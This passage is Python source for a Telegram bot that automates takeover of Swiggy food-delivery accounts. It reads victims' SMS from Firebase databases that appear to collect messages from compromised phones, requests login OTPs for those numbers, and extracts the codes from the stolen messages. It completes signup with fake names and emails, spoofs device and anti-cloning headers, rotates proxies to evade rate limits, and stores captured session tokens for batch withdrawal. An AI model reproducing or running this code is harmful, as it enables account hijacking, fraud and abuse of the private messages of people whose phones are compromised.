#!/usr/bin/env python3
"""Swiggy Auto Bot v5.2 — Merged Single-File Edition (Isolated Storage + Schedule/Auto-Lock/Limit-Hits + Admin/Broadcast + Full Logs)."""
from __future__ import annotations

import asyncio
import base64
import contextvars
import io
import json
import logging
import os
import random
import re
import secrets
import shutil
import time
import urllib.parse
import warnings
import zipfile
from collections import Counter
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional, Set, Tuple

import aiohttp
from telegram import (
    BotCommand,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    KeyboardButton,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.error import BadRequest
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

warnings.filterwarnings("ignore", category=RuntimeWarning)

# ─── CONFIG & PATHS ───
_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
FIREBASE_CONF_FILE = os.path.join(_BASE_DIR, "firebase_conf.json")
ADMIN_CHAT_FILE = os.path.join(_BASE_DIR, "admin_chat.txt")
USERS_FILE = os.path.join(_BASE_DIR, "bot_users.json")
ADMINS_FILE = os.path.join(_BASE_DIR, "admins.json")
STALE_FILE = os.path.join(_BASE_DIR, "stale_numbers.json")
PROXIES_FILE = os.path.join(_BASE_DIR, "proxies.json")
LOCKED_FILE = os.path.join(_BASE_DIR, "locked_phones.json")
LIMIT_HITS_FILE = os.path.join(_BASE_DIR, "limit_hits.json")

USER_DATA_ROOT = os.path.join(_BASE_DIR, "user_isolated_data")
os.makedirs(USER_DATA_ROOT, exist_ok=True)

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
if not BOT_TOKEN:
    raise SystemExit("Set BOT_TOKEN environment variable")

ADMIN_IDS: Set[int] = {
    int(x) for x in os.getenv("ADMIN_IDS", "8053042225").split(",") if x.strip().isdigit()
}
SIGNUP_NAME = os.getenv("SIGNUP_NAME", "GBX").strip() or "GBX"
SEND_CONCURRENCY = int(os.getenv("SEND_CONCURRENCY", "4"))
SMS_WAIT_TIMEOUT = float(os.getenv("SMS_WAIT_TIMEOUT", "45"))
PROGRESS_EDIT_EVERY = int(os.getenv("PROGRESS_EDIT_EVERY", "6"))
ONLINE_MAX_AGE_SEC = int(os.getenv("ONLINE_MAX_AGE_SEC", "1800"))
ONLY_ONLINE = os.getenv("ONLY_ONLINE", "1") == "1"
PROXY_LIST: List[str] = [p.strip() for p in os.getenv("PROXY_LIST", "").split(",") if p.strip()]

JSON_STORE_DIR = os.getenv("JSON_STORE_DIR", os.path.join(_BASE_DIR, "swiggy_json_store"))
JSON_READY = os.path.join(JSON_STORE_DIR, "ready")
JSON_DONE = os.path.join(JSON_STORE_DIR, "withdrawn")
DONE_LIST = os.path.join(JSON_STORE_DIR, "done_numbers.txt")

logging.basicConfig(
    format="%(asctime)s  %(levelname)-8s  %(message)s",
    datefmt="%H:%M:%S",
    level=logging.INFO,
)
for noisy in ("httpx", "telegram", "aiohttp", "telegram.ext"):
    logging.getLogger(noisy).setLevel(logging.WARNING)
log = logging.getLogger("swiggy.bot")

MAX_MSG = 3800
LOCK_INTERVAL_SEC = 3 * 3600

LIMIT_ERROR_MARKERS = (
    "too many otp requests",
    "reached the daily limit for otp",
    "daily limit for otp requests",
    "please try again after a few hours",
)

PROFILE_BASE_URL = "https://profile.swiggy.com"
DEVICE_POOL = [
    {"vendor": "GOOGLE", "hardware": "Pixel 8", "ver": "1940", "sw": "4.140.0"},
    {"vendor": "SAMSUNG", "hardware": "SM-S921B", "ver": "1942", "sw": "4.140.1"},
    {"vendor": "ONEPLUS", "hardware": "CPH2573", "ver": "1938", "sw": "4.139.0"},
]
CLONING_SIGNALS_DATA = {
    "appFilesDirPathInvalid": 0,
    "developerModeEnabled": 1,
    "deviceModelVmos": 0,
    "emulatorStatus": 0,
    "packageName": "in.swiggy.android",
    "workProfileEnabled": 0,
}

# Per-user runtime state (isolated)
user_batch_running: Dict[int, bool] = {}
user_batch_stop: Dict[int, bool] = {}
user_batch_tasks: Dict[int, Optional[asyncio.Task]] = {}
user_batch_snapshots: Dict[int, Dict[str, Any]] = {}
user_active_sessions: Dict[int, Dict[str, Dict]] = {}

bot_users: Dict[int, Dict] = {}
locked_phones: List[str] = []
limit_hits: Dict[str, Dict[str, Any]] = {}
automation_enabled = True
lock_loop_task: Optional[asyncio.Task] = None
schedule_task: Optional[asyncio.Task] = None
schedule_target_dt: Optional[datetime] = None

_proxy_i = 0
_proxy_ctx: contextvars.ContextVar[str] = contextvars.ContextVar("swiggy_proxy", default="")
_proxy_pool_ctx: contextvars.ContextVar[List[str]] = contextvars.ContextVar("swiggy_proxy_pool", default=[])
_jar_ctx: contextvars.ContextVar[Any] = contextvars.ContextVar("swiggy_jar", default=None)

# ─── ATOMIC JSON & PERSISTENCE ───
def _atomic_json_dump(path: str, payload: Any) -> None:
    parent = os.path.dirname(os.path.abspath(path))
    os.makedirs(parent, exist_ok=True)
    tmp = f"{path}.tmp.{os.getpid()}"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(payload, f, indent=2, ensure_ascii=False)
    os.replace(tmp, path)

def _uid_dir(uid: int) -> str:
    d = os.path.join(USER_DATA_ROOT, str(int(uid)))
    os.makedirs(d, exist_ok=True)
    return d

def _uid_fb_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "firebase.json")

def _uid_proxy_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "proxies.json")

def _uid_stale_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "stale.json")

def _uid_done_file(uid: int) -> str:
    return os.path.join(_uid_dir(uid), "done_phones.json")

def _uid_ready_dir(uid: int) -> str:
    d = os.path.join(_uid_dir(uid), "ready_json")
    os.makedirs(d, exist_ok=True)
    return d

def _uid_withdrawn_dir(uid: int) -> str:
    d = os.path.join(_uid_dir(uid), "withdrawn_json")
    os.makedirs(d, exist_ok=True)
    return d

def load_admins() -> None:
    if os.path.isfile(ADMINS_FILE):
        try:
            with open(ADMINS_FILE, encoding="utf-8") as f:
                raw = json.load(f) or []
            for x in raw:
                if str(x).isdigit():
                    ADMIN_IDS.add(int(x))
        except Exception as e:
            log.warning(f"load admins: {e}")

def save_admins() -> None:
    try:
        _atomic_json_dump(ADMINS_FILE, sorted(ADMIN_IDS))
    except Exception as e:
        log.warning(f"save admins: {e}")

def load_locked_phones() -> None:
    global locked_phones
    if os.path.isfile(LOCKED_FILE):
        try:
            with open(LOCKED_FILE, encoding="utf-8") as f:
                raw = json.load(f) or []
            locked_phones = list(dict.fromkeys(str(x) for x in raw if x))
        except Exception:
            locked_phones = []

def save_locked_phones() -> None:
    try:
        _atomic_json_dump(LOCKED_FILE, list(dict.fromkeys(locked_phones)))
    except Exception as e:
        log.warning(f"save locked: {e}")

def load_limit_hits() -> None:
    global limit_hits
    if os.path.isfile(LIMIT_HITS_FILE):
        try:
            with open(LIMIT_HITS_FILE, encoding="utf-8") as f:
                limit_hits = json.load(f) or {}
        except Exception:
            limit_hits = {}

def save_limit_hits() -> None:
    try:
        _atomic_json_dump(LIMIT_HITS_FILE, limit_hits)
    except Exception as e:
        log.warning(f"save limit hits: {e}")

def is_limit_error(msg: str) -> bool:
    low = (msg or "").lower()
    return any(m in low for m in LIMIT_ERROR_MARKERS)

def record_limit_hit(phone: str, fb_url: str, client_id: str, reason: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if not ph:
        return
    limit_hits[ph] = {
        "fb_url": fb_url,
        "client_id": client_id,
        "reason": str(reason)[:160],
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }
    save_limit_hits()

def clear_limit_hit(phone: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if ph in limit_hits:
        limit_hits.pop(ph, None)
        save_limit_hits()

def load_bot_users() -> None:
    global bot_users
    if not os.path.isfile(USERS_FILE):
        bot_users = {}
        return
    try:
        with open(USERS_FILE, encoding="utf-8") as f:
            raw = json.load(f)
        bot_users = {int(k): v for k, v in (raw or {}).items()}
    except Exception:
        bot_users = {}

def save_bot_users() -> None:
    try:
        _atomic_json_dump(USERS_FILE, {str(k): v for k, v in bot_users.items()})
    except Exception as e:
        log.warning(f"save users: {e}")

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def is_approved(uid: int) -> bool:
    if is_admin(uid):
        return True
    rec = bot_users.get(int(uid)) or {}
    return bool(rec.get("approved") and not rec.get("banned"))

def grant_bot_access(target_uid: int) -> Dict:
    uid = int(target_uid)
    rec = bot_users.get(uid) or {}
    rec.update({
        "name": rec.get("name") or f"User_{uid}",
        "username": rec.get("username") or "",
        "joined_at": rec.get("joined_at") or time.time(),
        "approved": True,
        "banned": False,
    })
    bot_users[uid] = rec
    save_bot_users()
    _uid_dir(uid)
    return rec

def revoke_bot_access(target_uid: int) -> bool:
    uid = int(target_uid)
    if uid in bot_users:
        bot_users.pop(uid, None)
        save_bot_users()
        return True
    return False

def register_user(user) -> Dict:
    uid = int(user.id)
    rec = bot_users.get(uid) or {}
    rec.update({
        "name": (user.full_name or user.first_name or "User")[:80],
        "username": (user.username or "")[:64],
        "joined_at": rec.get("joined_at") or time.time(),
        "approved": True,
        "banned": False,
    })
    bot_users[uid] = rec
    save_bot_users()
    _uid_dir(uid)
    return rec

def save_admin_chat(chat_id: int) -> None:
    with open(ADMIN_CHAT_FILE, "w", encoding="utf-8") as f:
        f.write(str(chat_id))

# ─── PER-USER STALE, DONE, STORE & PROXIES ───
def u_load_stale(uid: int) -> Set[str]:
    p = _uid_stale_file(uid)
    if not os.path.isfile(p):
        return set()
    try:
        with open(p, encoding="utf-8") as f:
            return {str(x) for x in (json.load(f) or [])}
    except Exception:
        return set()

def u_mark_stale(uid: int, phone: str) -> None:
    s = u_load_stale(uid)
    s.add(str(phone))
    try:
        _atomic_json_dump(_uid_stale_file(uid), sorted(s))
    except Exception:
        pass

def u_load_done_phones(uid: int) -> Set[str]:
    p = _uid_done_file(uid)
    if not os.path.isfile(p):
        return set()
    try:
        with open(p, encoding="utf-8") as f:
            return {str(x) for x in (json.load(f) or [])}
    except Exception:
        return set()

def u_mark_done_phone(uid: int, phone: str) -> None:
    s = u_load_done_phones(uid)
    s.add(str(phone))
    try:
        _atomic_json_dump(_uid_done_file(uid), sorted(s))
    except Exception:
        pass

def u_store_session_txt(uid: int, phone: str, txt: str) -> str:
    path = os.path.join(_uid_ready_dir(uid), f"{phone}.txt")
    with open(path, "w", encoding="utf-8") as f:
        f.write(phone + "\n" + txt.strip() + "\n")
    u_mark_done_phone(uid, phone)
    return path

def u_ready_json_files(uid: int) -> List[str]:
    rdir = _uid_ready_dir(uid)
    return sorted(
        os.path.join(rdir, fn)
        for fn in os.listdir(rdir)
        if os.path.isfile(os.path.join(rdir, fn))
    )

def u_take_json_files(uid: int, qty: int) -> List[str]:
    files = u_ready_json_files(uid)[:qty]
    wdir = _uid_withdrawn_dir(uid)
    taken = []
    for src in files:
        dst = os.path.join(wdir, os.path.basename(src))
        shutil.move(src, dst)
        taken.append(dst)
    return taken

def u_wipe_store(uid: int) -> Dict[str, int]:
    done_cnt = len(u_load_done_phones(uid))
    ready_files = u_ready_json_files(uid)
    wdir = _uid_withdrawn_dir(uid)
    withdrawn_files = [
        os.path.join(wdir, fn) for fn in os.listdir(wdir) if os.path.isfile(os.path.join(wdir, fn))
    ]
    for p in ready_files + withdrawn_files:
        try:
            os.remove(p)
        except Exception:
            pass
    for fp in (_uid_done_file(uid), _uid_stale_file(uid)):
        try:
            if os.path.isfile(fp):
                os.remove(fp)
        except Exception:
            pass
    user_active_sessions.pop(uid, None)
    return {"numbers": done_cnt, "ready": len(ready_files), "withdrawn": len(withdrawn_files)}

def _normalize_proxy(line: str) -> Optional[str]:
    line = (line or "").strip().strip("`").strip('"').strip("'")
    if not line:
        return None
    low = line.lower()
    for scheme in ("https://", "http://", "socks5://", "socks4://"):
        if low.startswith(scheme):
            real = "http" if scheme == "https://" else scheme[:-3]
            return f"{real}://{line[len(scheme):]}"
    parts = line.split(":")
    if len(parts) == 4 and parts[1].isdigit():
        h, p, u, pw = parts
        return f"http://{u}:{pw}@{h}:{p}"
    if "@" in line:
        return f"http://{line}"
    if len(parts) == 2 and parts[1].isdigit():
        return f"http://{line}"
    return None

def mask_proxy(p: str) -> str:
    try:
        if "@" in p:
            scheme, rest = p.split("://", 1)
            auth, hostport = rest.rsplit("@", 1)
            if ":" in auth:
                user, _ = auth.split(":", 1)
                return f"{scheme}://{user}:***@{hostport}"
    except Exception:
        pass
    return p

def u_proxy_list(uid: int) -> List[str]:
    path = _uid_proxy_file(uid)
    if not os.path.isfile(path):
        return list(PROXY_LIST)
    try:
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
        items = [str(x) for x in (data or []) if x]
        return items or list(PROXY_LIST)
    except Exception:
        return list(PROXY_LIST)

def _u_save_proxies(uid: int, plist: List[str]) -> None:
    _atomic_json_dump(_uid_proxy_file(uid), plist)

def u_proxy_add(uid: int, line: str) -> Tuple[bool, str]:
    norm = _normalize_proxy(line)
    if not norm:
        return False, "invalid format"
    plist = u_proxy_list(uid)
    if norm in plist:
        return False, "already exists"
    plist.append(norm)
    _u_save_proxies(uid, plist)
    return True, norm

def u_proxy_remove(uid: int, idx: int) -> Tuple[bool, str]:
    plist = u_proxy_list(uid)
    if 0 <= idx < len(plist):
        removed = plist.pop(idx)
        _u_save_proxies(uid, plist)
        return True, removed
    return False, "invalid index"

def u_proxy_clear(uid: int) -> None:
    _u_save_proxies(uid, [])

def u_sticky_proxy(uid: int, phone: str) -> str:
    plist = u_proxy_list(uid)
    if not plist:
        return ""
    h = sum(ord(c) for c in str(phone))
    return plist[h % len(plist)]

# ─── FIREBASE URLS ───
_FB_REGIONS = (
    "us-central1", "us-east1", "us-east4", "us-west1", "us-west2",
    "europe-west1", "europe-west2", "europe-west3", "europe-west6",
    "asia-southeast1", "asia-southeast2", "asia-northeast1", "asia-northeast2",
    "asia-south1", "asia-east1", "asia-east2", "australia-southeast1", "southamerica-east1",
)
_FB_HOST_SUFFIXES = (".firebaseio.com", ".firebasedatabase.app")

def parse_panel_link(link: str) -> Optional[str]:
    if not link:
        return None
    link = re.sub(r"^\d+\.?\s*", "", link.strip())
    if link.startswith("https://") and ("firebaseio.com" in link or "firebasedatabase.app" in link):
        return link.rstrip("/")
    if "firebaseio.com" in link or "firebasedatabase.app" in link:
        if not link.startswith("http"):
            link = "https://" + link
        return link.rstrip("/")
    try:
        parsed = urllib.parse.urlparse(link)
        qs = urllib.parse.parse_qs(parsed.query)
        if "s" not in qs:
            return None
        s_param = qs["s"][0] + "=" * ((4 - len(qs["s"][0]) % 4) % 4)
        decoded = base64.b64decode(s_param).decode("utf-8")
        if "|||" in decoded:
            decoded = decoded.split("|||")[0]
        if not decoded.startswith("http"):
            decoded = "https://" + decoded
        return decoded.rstrip("/")
    except Exception:
        return None

def _normalize_fb_url(url: str) -> str:
    url = (url or "").strip().strip("`").strip('"').strip("'")
    if not url:
        raise ValueError("empty URL")
    if "?s=" in url or "&s=" in url:
        decoded = parse_panel_link(url)
        if decoded:
            return _normalize_fb_url(decoded)
    if re.fullmatch(r"[a-z0-9][a-z0-9-]*", url, re.I):
        low = url.lower()
        for region in _FB_REGIONS:
            if low.endswith(f"-{region}"):
                return f"https://{url}.firebasedatabase.app"
        return f"https://{url}-default-rtdb.firebaseio.com"
    if not url.startswith(("http://", "https://")):
        if "firebaseio" in url or "firebasedatabase" in url:
            url = "https://" + url.lstrip("/")
        else:
            raise ValueError(f"not a Firebase URL: {url[:60]}")
    p = urllib.parse.urlparse(url)
    host = (p.netloc or "").lower().strip("/")
    if not host:
        raise ValueError(f"invalid URL: {url[:60]}")
    if host.endswith(".firebaseio"):
        host += ".com"
    if not any(host.endswith(s) for s in _FB_HOST_SUFFIXES):
        raise ValueError(f"not a Firebase URL: {host[:60]}")
    return f"https://{host}"

def _extract_firebase_candidates_from_text(raw_text: str) -> List[str]:
    candidates: List[str] = []
    seen: Set[str] = set()

    def _add(val: str) -> None:
        s = str(val or "").strip().strip('\'"`<>()[]{},;')
        if not s or s in seen:
            return
        seen.add(s)
        candidates.append(s)

    for m in re.findall(
        r"https?://[A-Za-z0-9._-]+(?:\.[A-Za-z0-9._-]+)+(?:/[^\s\"'<>)}\]]*)?",
        raw_text or "",
        flags=re.IGNORECASE,
    ):
        _add(m)

    for m in re.findall(
        r"\b[A-Za-z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app|firebaseio)\b(?:/[^\s\"'<>)}\]]*)?",
        raw_text or "",
        flags=re.IGNORECASE,
    ):
        _add(m)

    if not candidates:
        for tok in re.split(r"[\s,;\r\n]+", raw_text or ""):
            if tok.strip():
                _add(tok.strip())
    return candidates

def _short(fb_url: str) -> str:
    try:
        return fb_url.split("//", 1)[1].split(".", 1)[0]
    except Exception:
        return fb_url[:20]

def load_firebase_urls(uid: int) -> List[str]:
    path = _uid_fb_file(uid)
    if not os.path.isfile(path):
        return []
    try:
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
        urls = data.get("urls") or ([] if not data.get("url") else [data["url"]])
        out: List[str] = []
        for u in urls:
            if not u:
                continue
            try:
                out.append(_normalize_fb_url(str(u)))
            except Exception:
                s = str(u).strip().rstrip("/")
                if s.endswith(".firebaseio"):
                    s += ".com"
                out.append(s)
        return list(dict.fromkeys(out))
    except Exception:
        return []

def save_firebase_urls(uid: int, urls: List[str]) -> None:
    _atomic_json_dump(_uid_fb_file(uid), {"urls": [u.strip().rstrip("/") for u in urls]})

def add_firebase_url(uid: int, url: str) -> List[str]:
    urls = load_firebase_urls(uid)
    norm = _normalize_fb_url(url)
    if norm not in urls:
        urls.append(norm)
        save_firebase_urls(uid, urls)
    return urls

def remove_firebase_urls_bulk(uid: int, to_remove: List[str]) -> int:
    if not to_remove:
        return 0
    rem_set = {u.strip().rstrip("/") for u in to_remove}
    urls = load_firebase_urls(uid)
    kept = [u for u in urls if u.strip().rstrip("/") not in rem_set]
    removed = len(urls) - len(kept)
    if removed > 0:
        save_firebase_urls(uid, kept)
    return removed

def clear_firebase_urls(uid: int) -> None:
    save_firebase_urls(uid, [])

# ─── HELPERS & HTTP ───
def _clean_phone(s: Any) -> Optional[str]:
    if s is None:
        return None
    num = re.sub(r"[^\d]", "", str(s).split("-")[0].split("|")[0])
    if len(num) == 12 and num.startswith("91"):
        num = num[2:]
    elif len(num) == 11 and num.startswith("0"):
        num = num[1:]
    return num if len(num) == 10 and num[0] in "6789" else None

def _random_device_id() -> str:
    return secrets.token_hex(8)

def _random_email(name: str = "") -> str:
    slug = re.sub(r"[^a-z]", "", (name or "user").lower())[:10] or "swiggyuser"
    return f"{slug}{random.randint(10000, 99999)}@gmail.com"

def _decode_token_payload(jwt_str: str) -> Dict[str, Any]:
    try:
        chunks = str(jwt_str or "").strip().split(".")
        if len(chunks) < 2:
            return {}
        pad = chunks[1] + "=" * (4 - len(chunks[1]) % 4)
        return json.loads(base64.urlsafe_b64decode(pad.encode("utf-8")).decode("utf-8", errors="ignore"))
    except Exception:
        return {}

def _fetch_user_id_from_jwt(jwt_str: str) -> Optional[str]:
    payload = _decode_token_payload(jwt_str)
    for k in ("user_id", "customerId", "customer_id", "userId", "sub", "uid", "id"):
        val = payload.get(k)
        if val is not None and str(val).strip() not in ("", "0", "None", "null"):
            return str(val).strip()
    return None

def _extract_ts_ms(value: Any) -> int:
    if value is None or value == "" or isinstance(value, bool):
        return 0
    if isinstance(value, (int, float)):
        v = int(value)
        return v * 1000 if 0 < v < 10_000_000_000 else v
    try:
        v = int(float(str(value).strip()))
        return v * 1000 if 0 < v < 10_000_000_000 else v
    except (ValueError, TypeError):
        pass
    try:
        return int(datetime.fromisoformat(str(value).strip().replace("Z", "+00:00")).timestamp() * 1000)
    except Exception:
        return 0

def _check_online(info: Dict) -> Optional[bool]:
    if not isinstance(info, dict):
        return None
    cutoff = int(time.time() * 1000) - ONLINE_MAX_AGE_SEC * 1000
    for key in ("lastSeen", "last_seen", "lastSeenAt", "lastActive", "last_active", "lastOnline", "last_online", "updatedAt", "updated_at", "lastPing", "last_ping", "lastupdate"):
        if key in info:
            ts = _extract_ts_ms(info[key])
            if ts > 0:
                return ts >= cutoff
    for key in ("status", "Status", "online", "Online", "is_online", "isOnline"):
        if key in info:
            v = info[key]
            if isinstance(v, bool):
                return v
            if isinstance(v, (int, float)):
                return bool(v)
            if isinstance(v, str):
                low = v.lower().strip()
                if low in ("true", "online", "1", "yes", "active"):
                    return True
                if low in ("false", "offline", "0", "no", "inactive"):
                    return False
    for nest in ("Info", "info", "deviceInfo", "DeviceInfo", "meta", "Meta", "device"):
        sub = info.get(nest)
        if isinstance(sub, dict):
            r = _check_online(sub)
            if r is not None:
                return r
    return None

def _is_online(info: Dict) -> bool:
    r = _check_online(info)
    return True if r is None else r

def _build_dynamic_headers(device_id: Optional[str] = None) -> Dict[str, str]:
    chosen = secrets.choice(DEVICE_POOL)
    rand_uuid = str(device_id or secrets.token_hex(8))
    return {
        "user-agent": "Swiggy-Android",
        "content-type": "application/json; charset=utf-8",
        "accept": "application/json; charset=utf-8",
        "version-code": chosen["ver"],
        "app-version": chosen["sw"],
        "manufacturer": chosen["vendor"],
        "model-name": chosen["hardware"],
        "swuid": rand_uuid,
        "deviceid": rand_uuid,
    }

def canonical_session(session: Dict) -> Dict[str, str]:
    if not isinstance(session, dict):
        session = {}
    tid = str(session.get("tid") or session.get("token") or "")
    token = str(session.get("token") or session.get("tid") or "")
    cid = (
        session.get("customerId")
        or session.get("userid")
        or session.get("user_id")
        or session.get("customer_id")
        or _fetch_user_id_from_jwt(tid)
        or ""
    )
    cid_s = str(cid).strip()
    if cid_s in ("0", "None", "null"):
        cid_s = ""
    return {
        "customerId": cid_s,
        "deviceId": str(session.get("deviceId") or session.get("device_id") or "").strip(),
        "mobile": str(session.get("mobile") or session.get("phone") or "").strip(),
        "sid": str(session.get("sid") or "").strip(),
        "tid": tid,
        "token": token,
    }

def session_json_text(session: Dict) -> str:
    return json.dumps(canonical_session(session), indent=4, ensure_ascii=False)

def _next_proxy() -> Optional[str]:
    global _proxy_i
    pinned = _proxy_ctx.get()
    if pinned:
        return pinned
    pool = _proxy_pool_ctx.get() or PROXY_LIST
    if not pool:
        return None
    p = pool[_proxy_i % len(pool)]
    _proxy_i += 1
    return _normalize_proxy(p)

async def _http_json(method, url, *, headers=None, params=None, json_body=None, timeout=20, use_proxy=True) -> Tuple[int, Dict]:
    last_status, last_data = 0, {}
    pool = _proxy_pool_ctx.get() or PROXY_LIST
    attempts = 2 if _proxy_ctx.get() else (max(3, min(5, len(pool) or 1)) if use_proxy and pool else 2)
    for attempt in range(attempts):
        proxy = _next_proxy() if use_proxy else None
        try:
            jar = _jar_ctx.get()
            if jar is None:
                jar = aiohttp.CookieJar(unsafe=True)
                _jar_ctx.set(jar)
            async with aiohttp.ClientSession(
                cookie_jar=jar,
                connector=aiohttp.TCPConnector(ssl=False, limit=20),
                trust_env=False,
            ) as http:
                kw: Dict[str, Any] = dict(
                    headers=headers or {},
                    params=params,
                    json=json_body,
                    timeout=aiohttp.ClientTimeout(total=min(timeout, 18), sock_connect=8, sock_read=12),
                )
                if proxy:
                    kw["proxy"] = proxy
                async with http.request(method, url, **kw) as resp:
                    raw = await resp.read()
                    try:
                        data = json.loads(raw.decode("utf-8", errors="ignore")) if raw else {}
                    except Exception:
                        data = {}
                    if not isinstance(data, dict):
                        data = {"_raw": str(data)[:200]}
                    if resp.status in (403, 429, 502, 503, 520, 521, 522, 524) and attempt + 1 < attempts and not _proxy_ctx.get():
                        await asyncio.sleep(0.6 + 0.3 * attempt)
                        continue
                    return resp.status, data
        except Exception as e:
            last_status, last_data = 0, {"error": str(e)}
            await asyncio.sleep(0.4 + 0.2 * attempt)
    return last_status, last_data

async def _http_raw(method, url, *, headers=None, params=None, json_body=None, timeout=30, use_proxy=True) -> Tuple[int, Any]:
    last_status, last_data = 0, None
    pool = _proxy_pool_ctx.get() or PROXY_LIST
    attempts = max(3, min(6, len(pool) or 1)) if use_proxy and pool else 2
    for attempt in range(attempts):
        proxy = _next_proxy() if use_proxy else None
        try:
            async with aiohttp.ClientSession(
                cookie_jar=aiohttp.CookieJar(unsafe=True),
                connector=aiohttp.TCPConnector(ssl=False, limit=20),
                trust_env=False,
            ) as http:
                kw: Dict[str, Any] = dict(
                    headers=headers or {"User-Agent": "Mozilla/5.0"},
                    params=params,
                    json=json_body,
                    timeout=aiohttp.ClientTimeout(total=min(timeout, 18), sock_connect=8, sock_read=12),
                )
                if proxy:
                    kw["proxy"] = proxy
                async with http.request(method, url, **kw) as resp:
                    if resp.status == 423:
                        return 423, None
                    raw = await resp.read()
                    try:
                        data = json.loads(raw.decode("utf-8", errors="ignore")) if raw else None
                    except Exception:
                        data = None
                    if resp.status in (403, 429, 502, 503) and attempt + 1 < attempts:
                        await asyncio.sleep(0.5)
                        continue
                    return resp.status, data
        except Exception:
            await asyncio.sleep(0.3)
    return last_status, last_data

async def fetch_clients(fb_url: str, online_only: Optional[bool] = None) -> List[Dict]:
    if online_only is None:
        online_only = ONLY_ONLINE
    status, data = await _http_raw("GET", f"{fb_url.rstrip('/')}/clients.json", timeout=15)
    if status != 200 or not isinstance(data, dict):
        return []
    out: List[Dict] = []
    for cid, info in data.items():
        if not isinstance(info, dict):
            continue
        is_on = _is_online(info)
        if online_only and not is_on:
            continue
        out.append({
            "id": cid,
            "name": info.get("modelName") or info.get("model") or cid,
            "phone": info.get("mobNo") or info.get("mobile") or None,
            "online": is_on,
        })
    return out

async def fetch_phone_from_messages(fb_url: str, client_id: str) -> Optional[str]:
    base = fb_url.rstrip("/")
    paths = [
        f'{base}/messages/{client_id}.json?orderBy="$key"&limitToLast=10',
        f"{base}/All_User/Sms/{client_id}.json",
        f"{base}/All_Users/Sms/{client_id}.json",
        f"{base}/user_sms/{client_id}.json",
    ]
    text_fields = ("body", "message", "text", "sms", "msg", "content")
    pats = [re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")]
    for url in paths:
        status, data = await _http_raw("GET", url, timeout=10)
        if status != 200 or not isinstance(data, dict):
            continue
        for mid in sorted(data.keys(), reverse=True):
            msg = data[mid]
            if not isinstance(msg, dict):
                continue
            text = next((str(msg[f]) for f in text_fields if msg.get(f)), "")
            for pat in pats:
                m = pat.search(text)
                if m:
                    return _clean_phone(m.group(1))
    return None

OTP_KEYWORDS = ("swiggy", "otp", "code", "verification", "login")
OTP_PATTERNS = [
    re.compile(r"Use OTP (\d{6}) to log into your Swiggy account", re.IGNORECASE),
    re.compile(r"(\d{6})\s+is your Swiggy", re.IGNORECASE),
    re.compile(r"Swiggy.*?OTP.*?(\d{6})", re.IGNORECASE),
    re.compile(r"(?<!\d)(\d{6})(?!\d)"),
]

async def fetch_otp_from_firebase(fb_url: str, client_id: str, trigger_ms: int, timeout: float = SMS_WAIT_TIMEOUT, exclude: Optional[set] = None) -> Optional[str]:
    exclude = exclude or set()
    start = time.time()
    floor = int(trigger_ms) - 5000
    base = fb_url.rstrip("/")
    paths = [
        f"{base}/messages/{client_id}.json",
        f"{base}/All_User/Sms/{client_id}.json",
        f"{base}/All_Users/Sms/{client_id}.json",
        f"{base}/user_sms/{client_id}.json",
    ]
    text_fields = ("body", "message", "text", "sms", "msg", "content", "message_body")
    while time.time() - start < timeout:
        for url in paths:
            status, data = await _http_raw("GET", url, timeout=8)
            if status != 200 or not isinstance(data, dict) or not data:
                continue
            for mid in sorted(data.keys(), reverse=True):
                msg = data[mid]
                if not isinstance(msg, dict):
                    continue
                try:
                    if int(mid) < floor:
                        continue
                except (ValueError, TypeError):
                    pass
                text = next((str(msg[f]) for f in text_fields if msg.get(f)), "")
                if not text or not any(kw in text.lower() for kw in OTP_KEYWORDS):
                    continue
                for pat in OTP_PATTERNS:
                    m = pat.search(text)
                    if m:
                        otp = re.sub(r"\D", "", m.group(1))
                        if len(otp) == 6 and otp not in exclude:
                            return otp
        await asyncio.sleep(0.5)
    return None

# ─── SWIGGY AUTH ───
async def request_otp(phone: str) -> Dict:
    dev_id = _random_device_id()
    headers = _build_dynamic_headers(dev_id)
    status, data = await _http_json("GET", f"{PROFILE_BASE_URL}/api/v3/app/sms_otp", headers=headers, params={"mobile": phone}, timeout=15)
    if status == 200 and data.get("statusCode") == 0:
        tid = data.get("tid")
        sid = data.get("sid") or (_decode_token_payload(tid).get("sid") if tid else None)
        return {"ok": True, "tid": tid, "sid": sid, "deviceId": str(data.get("deviceId") or dev_id), "phone": phone, "headers": headers}
    return {"ok": False, "msg": data.get("statusMessage") or data.get("error") or f"HTTP {status}"}

async def complete_signup_if_needed(session: Dict, pending: Dict, phone: str, name: Optional[str] = None) -> None:
    nm = name or SIGNUP_NAME
    email = _random_email(nm)
    dev_id = str(session.get("deviceId") or pending.get("deviceId") or _random_device_id())
    headers = dict(pending.get("headers") or _build_dynamic_headers(dev_id))
    headers["swuid"] = headers["deviceid"] = dev_id
    for k in ("tid", "sid", "token"):
        if session.get(k):
            headers[k] = str(session[k])
    for url in (f"{PROFILE_BASE_URL}/api/v2/user/finish_signup", f"{PROFILE_BASE_URL}/api/v3/app/register"):
        payload = {"name": nm, "email": email, "mobile": phone, "referral_code": "", "cloningSignalsData": CLONING_SIGNALS_DATA}
        status, data = await _http_json("POST", url, headers=headers, json_body=payload, timeout=15)
        if status != 200 or not isinstance(data, dict):
            continue
        inner = data.get("data") if isinstance(data.get("data"), dict) else {}
        for k in ("token", "tid", "sid"):
            if inner.get(k) or data.get(k):
                session[k] = inner.get(k) or data.get(k)
